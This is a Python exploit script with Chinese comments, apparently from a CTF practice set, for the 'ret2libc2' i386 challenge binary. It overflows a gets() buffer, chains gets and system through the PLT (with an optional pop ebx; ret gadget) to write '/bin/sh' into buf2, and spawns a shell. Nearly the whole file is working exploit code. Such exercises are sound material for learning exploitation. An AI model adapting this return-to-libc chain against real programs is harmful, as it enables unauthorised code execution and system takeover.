#!/usr/bin/env python3
"""
ret2libc2 —— 程序没有 "/bin/sh"，先用 gets 写入 buf2，再 system(buf2)

程序：bamboofox ret2libc2（CTF-Wiki，i386，动态链接）
保护：Partial RELRO / No canary / NX enabled / No PIE
漏洞：gets(buf1) 栈溢出

两种等价方案（本脚本用 --scheme 选择，报告中对比）：
  A. 不依赖 pop gadget：
       [gets][system][buf2][buf2]
     gets 的返回地址正好是 system，gets 的参数槽同时充当 system 的返回地址；
     system 真正读取的参数是下一个 dword，仍然填 buf2。
  B. 用 pop ebx; ret 平衡栈：
       [gets][pop_ebx][buf2][system][fake_ret][buf2]
"""

from common import *

OFFSET = 112


def main():
    parser = build_parser("ret2libc2 exploit")
    parser.add_argument("--scheme", choices=["a", "b"], default="a",
                        help="a: 直接拼接（默认）；b: 用 pop ebx; ret 平衡栈")
    args = parser.parse_args()
    init()

    elf = ELF(bin_path("ret2libc2"))
    gets_plt = elf.plt["gets"]
    system_plt = elf.plt["system"]
    buf2 = elf.symbols["buf2"]
    pop_ebx = 0x0804843D

    log.info("gets@plt   = %#x", gets_plt)
    log.info("system@plt = %#x", system_plt)
    log.info("buf2       = %#x", buf2)
    check(elf.read(pop_ebx, 2) == b"\x5b\xc3", "0x804843d 处是 pop ebx; ret")

    if args.scheme == "a":
        payload = flat(
            b"A" * OFFSET,
            p32(gets_plt),
            p32(system_plt),   # gets 的返回地址，同时是 system 的“返回地址槽”
            p32(buf2),         # gets 的参数；也是 system 的返回地址
            p32(buf2),         # system 的参数
        )
        log.info("方案 A: [gets][system][buf2][buf2]")
    else:
        payload = flat(
            b"A" * OFFSET,
            p32(gets_plt),
            p32(pop_ebx),      # gets 返回后先弹掉参数
            p32(buf2),         # gets 的参数
            p32(system_plt),   # pop 后 ret 到 system
            p32(0xDEADBEEF),   # system 的返回地址
            p32(buf2),         # system 的参数
        )
        log.info("方案 B: [gets][pop_ebx][buf2][system][fake_ret][buf2]")

    p = process(bin_path("ret2libc2"))
    p.recvuntil(b"think ?")
    p.sendline(payload)
    # gets 会把这一行读进 buf2；用 \x00 结尾，避免残留换行影响 system
    p.sendline(b"/bin/sh\x00")
    return finish(p, args)


if __name__ == "__main__":
    raise SystemExit(0 if main() else 1)
